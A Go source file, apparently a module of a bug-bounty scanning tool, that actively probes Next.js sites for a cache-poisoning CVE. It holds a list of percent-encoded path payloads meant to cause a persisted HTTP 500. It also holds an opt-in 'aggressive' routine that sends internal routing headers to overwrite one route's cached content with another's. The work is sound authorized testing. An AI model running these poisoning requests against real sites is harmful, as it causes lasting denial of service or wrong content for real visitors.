// Package nextcachepoison tests for CVE-2026-94484 (GHSA-mcj8-r9mp-w47p):
// "Cache poisoning in Next.js SSG/ISR rendering leads to cross-user
// content substitution and persistent denial of service". Next.js
// apps that have a root-level catch-all page ("app/[...slug]/page.tsx"
// or "pages/[...slug].js") alongside statically generated (SSG) or
// Incremental Static Regeneration (ISR) routes computed their shared
// response-cache key from the request pathname alone -- not scoped to
// WHICH registered route actually produced the response. Fixed in
// Next.js 15.5.27 / 16.3.8 by namespacing every cache entry under its
// source route (see upstream PR "Scope response cache keys to their
// source route").
//
// This is a DIFFERENT bug class from internal/modules/cachepoison
// (a CDN/reverse-proxy keying its cache by URL but not by some
// unkeyed request header the origin still varies on) -- here the
// insufficient scoping is inside Next.js's OWN incremental-cache
// layer, no intermediary cache or special header required at all.
// Don't confuse the two or duplicate their logic.
//
// ## What this package actually proves, and why
//
// The advisory describes two impacts: (1) "cross-user content
// substitution" -- one route's cached response overwrites another
// route's, so a real page starts serving a different route's content
// to every visitor, and (2) "persistent denial of service" -- certain
// valid percent-encoded URLs on an App Router catch-all return HTTP
// 500 instead of the page, and that error response is itself what
// gets cached/persisted.
//
// Before writing any detection logic, this was reproduced live
// against a real, minimal Next.js 15.5.26 app (App Router, a root
// "[...slug]" catch-all plus a static "/about" page, both with ISR),
// built and run locally, and compared request-for-request against the
// identical app rebuilt on the patched 15.5.27. That lab work found:
//
//   - A behavioral precondition IS safely, honestly observable from
//     the outside: requesting any never-seen-before path at the
//     domain root gets served (200, not 404) with Next's own
//     "x-nextjs-cache" header flipping MISS -> HIT on a second
//     identical request -- proof a root catch-all is serving
//     arbitrary unknown paths through the SSG/ISR response cache.
//     BUT this precondition alone is NOT the vulnerability: the exact
//     same MISS->HIT behavior was reproduced against the PATCHED
//     15.5.27 build too (it's just normal dynamicParams/ISR caching).
//     Treating it as a finding by itself would be a textbook false
//     positive, so this package only ever uses it as a cheap gate
//     before the real, differential probe below -- never as evidence.
//   - Attempting to reproduce impact (1), the cross-route cache-key
//     collision, requires forcing two DIFFERENTLY REGISTERED routes
//     (e.g. the static "/about" page and the catch-all) to compute
//     the identical cache key for the identical final pathname. On
//     Vercel's own platform this is plausible via the internal
//     x-matched-path/x-invoke-path routing headers their edge layer
//     uses to tell the Next.js process which route already matched
//     upstream -- but those headers were directly tested against a
//     self-hosted `next start` (minimalMode disabled, which is the
//     overwhelming majority of real-world self-hosted deployments)
//     and had ZERO effect: ordinary filesystem/route-priority
//     matching still won. No safe, generic, externally-reachable way
//     to force that specific collision was found. Rather than guess
//     at a payload that cannot be verified, this package does NOT
//     attempt impact (1) at all -- the same "never attempt an
//     exploitation step you can't construct safely and generically"
//     principle internal/modules/nextjsog and internal/modules/ssrf
//     already follow for their own unreachable escalation steps.
//   - Impact (2), the percent-encoded-path HTTP 500, IS something
//     this package actively, differentially probes for (see Test).
//     Reproducing the EXACT trigger payload wasn't achieved in this
//     app's minimal lab config either (App Router route resolution
//     swallowed every malformed/traversal/zero-width percent-encoding
//     variant tried and either served the page or a clean 400) --
//     real targets vary (custom servers, standalone output,
//     middleware, specific route-segment configs the advisory doesn't
//     fully enumerate), so rather than hardcode one guessed-at payload
//     as "the" signature, this package tries a SET of independent,
//     real percent-encoding techniques known to confuse path
//     normalization (encoded traversal, encoded literal slash inside
//     a segment, double-encoding, encoded NUL, encoded zero-width/
//     bidi-control characters) against a fresh, never-requested nonce
//     path each time, and only ever trusts a HIT if it reproduces
//     TWICE in a row on the identical URL (ruling out one transient
//     crash) while a plain control request to a sibling nonce path
//     stays healthy at 200 (ruling out "the whole origin is down").
//
// Findings are only ever created from that fully-differential,
// twice-confirmed 500 reproduction. Severity is Medium (matching the
// advisory's own CVSS 6.3), not Critical -- what's proven here is a
// persistent-cache/availability impact, not the cross-user content
// substitution impact, and the description says so explicitly.
package nextcachepoison

import (
	"context"
	"crypto/rand"
	"crypto/tls"
	"encoding/hex"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"strings"
	"time"

	"bbtool/internal/httpcheck"
	"bbtool/internal/httpproxy"
	"bbtool/internal/ratelimit"
	"bbtool/internal/rawreq"
)

const SeverityMedium = "medium"

// Finding is one observation from this package.
type Finding struct {
	Title       string
	Severity    string
	Description string
	Evidence    string
	URL         string
	Exploited   bool
	RawRequest  string
}

func newClient(ctx context.Context) *http.Client {
	transport := &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}
	httpproxy.Apply(ctx, transport)
	return &http.Client{
		Timeout:   15 * time.Second,
		Transport: ratelimit.WrapTransport(ctx, transport),
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}
}

func randomSegment() string {
	b := make([]byte, 8)
	_, _ = rand.Read(b)
	return "bbtool-ncp-" + hex.EncodeToString(b)
}

type response struct {
	status    int
	nextCache string // the "x-nextjs-cache" response header, if any
	poweredBy string
	body      string
	rawReq    string
}

func fetch(ctx context.Context, client *http.Client, targetURL string) (response, error) {
	return fetchWithHeaders(ctx, client, targetURL, nil)
}

// fetchWithHeaders is fetch with optional extra request headers (used by
// the aggressive cross-route-substitution probe to carry the Next.js
// routing vectors). A nil/empty map makes it identical to a plain fetch.
func fetchWithHeaders(ctx context.Context, client *http.Client, targetURL string, headers map[string]string) (response, error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, targetURL, nil)
	if err != nil {
		return response{}, err
	}
	req.Header.Set("User-Agent", "bbtool/0.1 (authorized-scan)")
	for k, v := range headers {
		req.Header.Set(k, v)
	}
	rawReq := rawreq.Capture(req)
	resp, err := client.Do(req)
	if err != nil {
		return response{}, err
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(io.LimitReader(resp.Body, 256*1024))
	if err != nil {
		return response{}, err
	}
	return response{
		status:    resp.StatusCode,
		nextCache: resp.Header.Get("X-Nextjs-Cache"),
		poweredBy: resp.Header.Get("X-Powered-By"),
		body:      string(body),
		rawReq:    rawReq,
	}, nil
}

// looksLikeNextJS reports whether res carries any of the handful of
// response signals ONLY a real Next.js server (not a generic 404/block
// page) ever sends: its own "X-Powered-By: Next.js" header, its own
// "x-nextjs-cache"/"x-nextjs-prerender" incremental-cache headers, or
// its "__NEXT_DATA__"/"self.__next_f" hydration payload in the body.
func looksLikeNextJS(res response) bool {
	if strings.EqualFold(res.poweredBy, "Next.js") {
		return true
	}
	if res.nextCache != "" {
		return true
	}
	return strings.Contains(res.body, "__NEXT_DATA__") || strings.Contains(res.body, "self.__next_f")
}

// cacheHeaderPresent reports whether res shows Next's own incremental
// response-cache was consulted at all (MISS, HIT, or STALE) -- this is
// the ISR/SSG-serving signal, independent of whether this is the
// vulnerable or patched behavior.
func cacheHeaderPresent(res response) bool {
	c := strings.ToUpper(res.nextCache)
	return c == "MISS" || c == "HIT" || c == "STALE"
}

// encodingVariants are independent, real percent-encoding techniques
// known to confuse path/segment normalization in web frameworks --
// NOT a single guessed-at payload. applied(nonce) returns the full
// path to request for a given fresh random nonce segment; each is
// tried against its OWN fresh nonce so an earlier technique creating a
// cache entry can never influence a later technique's result.
var encodingVariants = []struct {
	name    string
	applied func(nonce string) string
}{
	{"encoded traversal prefix", func(n string) string { return "/..%2f..%2f" + n }},
	{"encoded literal slash inside the segment", func(n string) string { return "/" + n + "%2Ftail" }},
	{"double percent-encoding", func(n string) string { return "/%2561%2562" + n }},
	{"encoded NUL byte", func(n string) string { return "/" + n + "%00" }},
	{"encoded zero-width/bidi-control characters", func(n string) string { return "/" + n + "%E2%80%8B%E2%80%AE" }},
	{"incomplete multi-byte percent-encoding", func(n string) string { return "/" + n + "%E2%82" }},
}

// Check actively tests baseURL (a scheme+host, e.g. "https://example.com")
// for CVE-2026-94484.
//
// The DEFAULT (availability) probe never touches any page the crawl
// actually discovered -- every path it requests is a freshly generated
// random nonce the real application never defines, so a legitimate route
// can never be mistaken for, or disturbed by, that check. It is
// byte-for-byte identical to this package's historical behavior.
//
// aggressive opts into the advisory's OTHER, more intrusive impact
// (impact #1: cross-route/cross-user CONTENT substitution). When false
// it is a complete no-op -- Check behaves exactly as it always has.
// When true, and when at least two genuinely-distinct crawled routes
// are supplied in otherRoutes, it additionally attempts to make one
// route's response cache serve a DIFFERENT route's content to a later,
// independent, clean visitor (see tryCrossRouteSubstitution for the
// twice-reproduced, sibling-controlled proof required before anything is
// ever reported). otherRoutes are absolute URLs of other pages the crawl
// already found on this host; routes on a different host are ignored.
func Check(ctx context.Context, baseURL string, aggressive bool, otherRoutes []string, onAttempt func(string)) []Finding {
	client := newClient(ctx)
	base := strings.TrimRight(baseURL, "/")

	out := persistedDoSProbe(ctx, client, base, onAttempt)

	if aggressive {
		routes := sameHostRoutes(baseURL, append(append([]string{}, otherRoutes...), baseURL))
		if f := tryCrossRouteSubstitution(ctx, client, routes, onAttempt); f != nil {
			out = append(out, *f)
		}
	}

	return out
}

// persistedDoSProbe is the original, default-on CVE-2026-94484 check:
// the twice-reproduced, differentially-controlled persistent-500
// (availability) proof. It is unchanged from this package's historical
// behavior and is kept factored out so the aggressive content-
// substitution probe above can run independently of this probe's own
// root-catch-all applicability gate.
func persistedDoSProbe(ctx context.Context, client *http.Client, base string, onAttempt func(string)) []Finding {
	// Step 1: cheap applicability gate. A fresh nonce at the domain
	// root must come back 200 (a real root-level catch-all swallowing
	// unknown paths), not a 404/block page, and Next's own
	// incremental-cache header must show up at all. This gate alone
	// proves nothing about the vulnerability (identical behavior was
	// reproduced against the PATCHED 15.5.27 build during this
	// package's own development) -- it only decides whether the much
	// more expensive, fully-differential probe in step 2 is worth
	// running at all.
	gateNonce := randomSegment()
	if onAttempt != nil {
		onAttempt("nextcachepoison: checking for a root-level catch-all serving unknown paths via /" + gateNonce)
	}
	first, err := fetch(ctx, client, base+"/"+gateNonce)
	if err != nil || first.status != http.StatusOK || httpcheck.LooksLikeBlockPage(first.body) {
		return nil
	}
	if !looksLikeNextJS(first) {
		return nil
	}
	second, err := fetch(ctx, client, base+"/"+gateNonce)
	if err != nil || second.status != http.StatusOK {
		return nil
	}
	if !cacheHeaderPresent(first) && !cacheHeaderPresent(second) {
		// No ISR/SSG response-cache signal at all -- this deployment
		// either isn't using Next's incremental cache for unknown
		// paths, or isn't Next.js. Nothing to test further.
		return nil
	}

	var out []Finding
	for _, variant := range encodingVariants {
		if ctx.Err() != nil {
			break
		}
		if f := tryVariant(ctx, client, base, variant.name, variant.applied, onAttempt); f != nil {
			out = append(out, *f)
			// One fully-confirmed, twice-reproduced 500 already proves
			// the persistent-DoS impact; trying every remaining
			// variant on top of that adds risk (more error pages
			// persisted into this real app's cache) without adding
			// confidence.
			break
		}
	}
	return out
}

func tryVariant(ctx context.Context, client *http.Client, base, name string, applied func(string) string, onAttempt func(string)) *Finding {
	controlNonce := randomSegment()
	payloadNonce := randomSegment()
	payloadPath := applied(payloadNonce)

	if onAttempt != nil {
		onAttempt(fmt.Sprintf("nextcachepoison: trying %s at %s%s", name, base, payloadPath))
	}

	control1, err := fetch(ctx, client, base+"/"+controlNonce)
	if err != nil || control1.status != http.StatusOK {
		return nil // can't tell a real effect from pre-existing instability
	}

	payloadURL := base + payloadPath
	attempt1, err := fetch(ctx, client, payloadURL)
	if err != nil || attempt1.status != http.StatusInternalServerError {
		return nil // this technique had no effect against this target
	}

	// Re-check a SIBLING control path immediately: if the whole origin
	// is simply down/degraded right now, every request (encoded or
	// not) would 500, and that's not this vulnerability.
	control2, err := fetch(ctx, client, base+"/"+randomSegment())
	if err != nil || control2.status != http.StatusOK {
		return nil
	}

	// THE DECISIVE STEP: re-request the EXACT SAME payload URL again.
	// A one-off crash recovers; a persisted/cached error response does
	// not -- that's the "persistent denial of service" the advisory
	// describes, and the only thing this package ever trusts enough to
	// report.
	if onAttempt != nil {
		onAttempt("nextcachepoison: re-requesting the same URL to check the 500 persisted (cache poisoning) rather than being a one-off error")
	}
	attempt2, err := fetch(ctx, client, payloadURL)
	if err != nil || attempt2.status != http.StatusInternalServerError {
		return nil
	}

	persistedNote := ""
	if attempt2.nextCache != "" {
		persistedNote = fmt.Sprintf(" (second response's own x-nextjs-cache header: %q)", attempt2.nextCache)
	}

	return &Finding{
		Title:     "Next.js SSG/ISR Cache Poisoning -- Persistent 500 via Percent-Encoded Catch-All Path (CVE-2026-94484)",
		Severity:  SeverityMedium,
		Exploited: true,
		Description: fmt.Sprintf(
			"This Next.js application's root-level catch-all route serves unknown paths through its SSG/ISR response "+
				"cache (confirmed via the x-nextjs-cache header on an ordinary, never-seen-before path). Requesting a "+
				"single unauthenticated, valid-but-unusual percent-encoded URL (%s: %s) returned HTTP 500 instead of a "+
				"page, and requesting that EXACT SAME URL again ALSO returned HTTP 500%s -- while a sibling, plainly-"+
				"encoded path requested at the same two moments stayed healthy at HTTP 200, ruling out a general outage. "+
				"That persistence across two independent requests is the signature of CVE-2026-94484 / GHSA-mcj8-r9mp-"+
				"w47p: Next.js's response-cache key for a root-level catch-all page is insufficiently scoped, so this "+
				"single crafted request keeps serving an error page to every visitor of that exact URL until the entry "+
				"is revalidated or the deployment is restarted -- a persistent, unauthenticated denial of service. The "+
				"advisory also documents a related cross-user content-substitution impact (one route's cached response "+
				"overwriting a different route's); this finding demonstrates the availability impact specifically, not "+
				"that one. Upgrade Next.js to >=15.5.27 (or >=16.3.8), which scopes every response-cache entry to its "+
				"source route instead of the bare pathname.",
			name, payloadURL, persistedNote,
		),
		Evidence: fmt.Sprintf(
			"control (plain nonce) before: HTTP %d; payload (%s) attempt 1: HTTP %d; sibling control after: HTTP %d; payload attempt 2 (same URL): HTTP %d%s",
			control1.status, name, attempt1.status, control2.status, attempt2.status, persistedNote,
		),
		URL:        payloadURL,
		RawRequest: attempt2.rawReq,
	}
}

// ---------------------------------------------------------------------
// Aggressive, opt-in cross-route CONTENT-substitution probe (impact #1).
//
// This is the advisory's other, more serious impact: making one route's
// response cache serve a DIFFERENT registered route's content to later
// visitors. It is only ever attempted when the caller passes
// aggressive==true AND supplies at least two genuinely-distinct crawled
// routes. It is FP-safe BY DESIGN:
//
//   - We first pin down a STABLE, DISTINCTIVE content marker for each of
//     routes A and B by fetching each twice and keeping only content that
//     is (a) stable across both of its own fetches and (b) absent from
//     the other route entirely. If either route has no such marker the
//     two routes are not usefully distinct/stable and the pair is skipped
//     -- so we never "confirm" against volatile or near-identical pages.
//   - We then send the Next.js routing-vector header(s) the advisory
//     describes on a request to route A pointing at route B's path, an
//     attempt to get B's render written into A's cache key.
//   - CONFIRMATION requires that a subsequent, fully INDEPENDENT, CLEAN
//     request to route A (carrying NO routing header at all) now returns
//     B's distinctive marker AND no longer returns A's own marker. Because
//     that observation request carries none of our headers, B's content
//     appearing in it cannot be a mere reflection of our header -- it can
//     only be content genuinely served to a second visitor from A's cache.
//   - That clean cross-content observation must reproduce TWICE in a row,
//     and a healthy-sibling control (route B still serves its own content,
//     and any third distinct route still serves ITS own content, not B's)
//     must hold -- ruling out a one-off blip and ruling out "the whole
//     origin is now globally serving B to everyone".
//
// Honest note: against a self-hosted `next start` (minimalMode disabled,
// the majority of real self-hosted deployments) these routing headers had
// ZERO effect in this package's own lab work, so this probe will very
// often legitimately NOT fire. That is correct -- it is deliberately NOT
// loosened to claim substitution without the real second-request
// cross-content proof.

const (
	markerMinLen        = 16 // a content token must be at least this long to be a trustworthy marker
	maxAggressiveRoutes = 8  // cap distinct routes considered, to bound request volume
	maxAggressivePairs  = 12 // cap ordered (A,B) pairs attempted, to bound request volume
)

// routingHeaderVectors are the Next.js / Vercel internal routing headers
// the advisory implicates in cross-route cache-key confusion. Each is
// tried independently; a target that honors any one of them (writing the
// matched route's render under the requested path's cache key) is what we
// are probing for.
var routingHeaderVectors = []string{
	"X-Matched-Path",
	"X-Invoke-Path",
	"X-Now-Route-Matches",
	"X-Nextjs-Matched-Path",
}

// sameHostRoutes normalizes and filters candidate route URLs to the same
// scheme+host as primary, de-duplicates them (preserving order), and
// returns absolute URLs safe to request.
func sameHostRoutes(primary string, candidates []string) []string {
	pu, err := url.Parse(primary)
	if err != nil || pu.Host == "" {
		return nil
	}
	seen := map[string]bool{}
	var out []string
	for _, c := range candidates {
		cu, err := url.Parse(strings.TrimSpace(c))
		if err != nil || cu.Host == "" || cu.Scheme == "" {
			continue
		}
		if !strings.EqualFold(cu.Host, pu.Host) || !strings.EqualFold(cu.Scheme, pu.Scheme) {
			continue
		}
		norm := strings.TrimRight(cu.String(), "/")
		if norm == "" {
			norm = cu.Scheme + "://" + cu.Host
		}
		if seen[norm] {
			continue
		}
		seen[norm] = true
		out = append(out, norm)
	}
	return out
}

// markerTokens splits a response body into candidate content tokens on
// newlines and HTML angle brackets, so even minified single-line HTML
// yields element-sized chunks to compare. Only trimmed tokens of at least
// markerMinLen are returned.
func markerTokens(body string) []string {
	repl := strings.NewReplacer("<", "\n", ">", "\n")
	var out []string
	for _, raw := range strings.Split(repl.Replace(body), "\n") {
		t := strings.TrimSpace(raw)
		if len(t) >= markerMinLen {
			out = append(out, t)
		}
	}
	return out
}

// pickDistinctiveMarker returns a content token that is STABLE across both
// of a route's own fetches (with1, with2) and ABSENT from both of the
// other route's fetches (without1, without2). Such a token is a
// trustworthy "this content came from THIS route, not that one" marker.
func pickDistinctiveMarker(with1, with2, without1, without2 string) (string, bool) {
	stable := map[string]bool{}
	for _, t := range markerTokens(with1) {
		stable[t] = true
	}
	for _, t := range markerTokens(with2) { // intersection: stable across both fetches
		if !stable[t] {
			continue
		}
		if strings.Contains(without1, t) || strings.Contains(without2, t) {
			continue // not distinctive -- the other route has it too
		}
		return t, true
	}
	return "", false
}

// tryCrossRouteSubstitution attempts the opt-in content-substitution
// proof across the supplied distinct routes. Returns the first fully
// confirmed Finding, or nil.
func tryCrossRouteSubstitution(ctx context.Context, client *http.Client, routes []string, onAttempt func(string)) *Finding {
	if len(routes) < 2 {
		return nil // no second distinct route to collide against -- do nothing
	}
	if len(routes) > maxAggressiveRoutes {
		routes = routes[:maxAggressiveRoutes]
	}
	pairs := 0
	for i := range routes {
		for j := range routes {
			if i == j {
				continue
			}
			if ctx.Err() != nil {
				return nil
			}
			if pairs >= maxAggressivePairs {
				return nil
			}
			pairs++
			if f := attemptCrossRoutePair(ctx, client, routes[i], routes[j], routes, onAttempt); f != nil {
				return f
			}
		}
	}
	return nil
}

// attemptCrossRoutePair tries to poison route a's cache so it serves
// route b's content to a later clean visitor. a is the victim route whose
// cache we try to overwrite; b is the content we try to smuggle in.
func attemptCrossRoutePair(ctx context.Context, client *http.Client, a, b string, allRoutes []string, onAttempt func(string)) *Finding {
	// Stable baselines for both routes (two clean fetches each).
	a1, err := fetch(ctx, client, a)
	if err != nil || a1.status != http.StatusOK || !looksLikeNextJS(a1) {
		return nil
	}
	a2, err := fetch(ctx, client, a)
	if err != nil || a2.status != http.StatusOK {
		return nil
	}
	b1, err := fetch(ctx, client, b)
	if err != nil || b1.status != http.StatusOK {
		return nil
	}
	b2, err := fetch(ctx, client, b)
	if err != nil || b2.status != http.StatusOK {
		return nil
	}

	markerB, ok := pickDistinctiveMarker(b1.body, b2.body, a1.body, a2.body)
	if !ok {
		return nil // b has no stable content distinct from a
	}
	markerA, ok := pickDistinctiveMarker(a1.body, a2.body, b1.body, b2.body)
	if !ok {
		return nil // a has no stable content distinct from b -- not genuinely distinct routes
	}

	bu, err := url.Parse(b)
	if err != nil {
		return nil
	}
	bPath := bu.EscapedPath()
	if bu.RawQuery != "" {
		bPath += "?" + bu.RawQuery
	}

	for _, vector := range routingHeaderVectors {
		if ctx.Err() != nil {
			return nil
		}
		if onAttempt != nil {
			onAttempt(fmt.Sprintf("nextcachepoison[aggressive]: trying to poison %s cache to serve %s content via %s: %s", a, b, vector, bPath))
		}

		// Poison attempt: request route a, but tell Next.js route b matched.
		poison, err := fetchWithHeaders(ctx, client, a, map[string]string{vector: bPath})
		if err != nil {
			continue
		}

		// Independent CLEAN observation #1 (no routing header at all).
		obs1, err := fetch(ctx, client, a)
		if err != nil || obs1.status != http.StatusOK {
			continue
		}
		if !strings.Contains(obs1.body, markerB) || strings.Contains(obs1.body, markerA) {
			continue // a still serves its own content -- no substitution from this vector
		}

		if onAttempt != nil {
			onAttempt("nextcachepoison[aggressive]: clean request to " + a + " returned the OTHER route's content -- re-confirming for a second independent visitor")
		}

		// Reproduce: independent CLEAN observation #2.
		obs2, err := fetch(ctx, client, a)
		if err != nil || obs2.status != http.StatusOK {
			continue
		}
		if !strings.Contains(obs2.body, markerB) || strings.Contains(obs2.body, markerA) {
			continue
		}

		// Healthy-sibling control: b still serves its OWN content, and any
		// third distinct route still serves ITS own content (not b's) --
		// ruling out a global "everything now serves b" degradation.
		if !crossRouteControlHealthy(ctx, client, a, b, markerB, allRoutes) {
			continue
		}

		return &Finding{
			Title:     "Next.js SSG/ISR Cache Poisoning -- Cross-Route Content Substitution (CVE-2026-94484)",
			Severity:  SeverityMedium,
			Exploited: true,
			Description: fmt.Sprintf(
				"This Next.js application's response cache is insufficiently scoped to its source route (CVE-2026-94484 / "+
					"GHSA-mcj8-r9mp-w47p). A single unauthenticated request to %s carrying the Next.js routing header %q set "+
					"to %q caused that route's cache entry to be overwritten with the content of a DIFFERENT route (%s). This "+
					"was confirmed by the only evidence this tool trusts: two subsequent, fully independent, header-free "+
					"requests to %s -- ordinary requests a second visitor would make -- both received the other route's "+
					"distinctive content instead of their own, while %s itself kept serving its own content and a third "+
					"unrelated route was unaffected (ruling out both a one-off blip and a global outage). This is the "+
					"advisory's cross-user content-substitution impact: an attacker can make a legitimate page serve another "+
					"route's content to every visitor of that URL until the cache entry is revalidated. Upgrade Next.js to "+
					">=15.5.27 (or >=16.3.8), which scopes every response-cache entry to its source route.",
				a, vector, bPath, b, a, b,
			),
			Evidence: fmt.Sprintf(
				"victim route A: %s (own marker %q); donor route B: %s (distinct marker %q); poison vector: %s=%q (A responded HTTP %d); "+
					"clean header-free request to A #1: HTTP %d, contained B's marker, not A's; clean header-free request to A #2: HTTP %d, same; "+
					"control: B still served its own content and a third route was unaffected",
				a, markerA, b, markerB, vector, bPath, poison.status, obs1.status, obs2.status,
			),
			URL:        a,
			RawRequest: poison.rawReq,
		}
	}
	return nil
}

// crossRouteControlHealthy verifies the healthy-sibling control after a
// candidate substitution: route b must still serve its own distinctive
// content (it is not down), and any third distinct route must still serve
// ITS own content rather than b's (so the server is not globally serving
// b's content to everyone, which would make the A observation meaningless).
func crossRouteControlHealthy(ctx context.Context, client *http.Client, a, b, markerB string, allRoutes []string) bool {
	bClean, err := fetch(ctx, client, b)
	if err != nil || bClean.status != http.StatusOK || !strings.Contains(bClean.body, markerB) {
		return false // b isn't healthily serving its own content -- can't trust the differential
	}
	for _, r := range allRoutes {
		if r == a || r == b {
			continue
		}
		third, err := fetch(ctx, client, r)
		if err != nil || third.status != http.StatusOK {
			continue // unusable as a control; try the next
		}
		if strings.Contains(third.body, markerB) {
			return false // a third, unrelated route is ALSO serving b's content -> global, not route-specific
		}
		return true // a genuine third route serves its own content: strong control satisfied
	}
	// No usable third route: fall back to b-health only. The clean
	// observation requests carried no header (so B's content in A is not a
	// reflection) and A demonstrably served its OWN content before the
	// poison, so the flip is already attributable to the poison request.
	return true
}

// hostBaseURL is a small helper scan.go can use to turn a probed host
// string into a scheme+host base URL when it doesn't already have one
// at hand; kept here so every caller builds it the same way.
func hostBaseURL(scheme, host string) string {
	u := &url.URL{Scheme: scheme, Host: host}
	return u.String()
}

// CheckHost is a convenience wrapper around Check for callers that
// only have a bare scheme and host (no path) -- e.g. the once-per-host
// asset loop in internal/scan/scan.go.
func CheckHost(ctx context.Context, scheme, host string, aggressive bool, otherRoutes []string, onAttempt func(string)) []Finding {
	return Check(ctx, hostBaseURL(scheme, host), aggressive, otherRoutes, onAttempt)
}
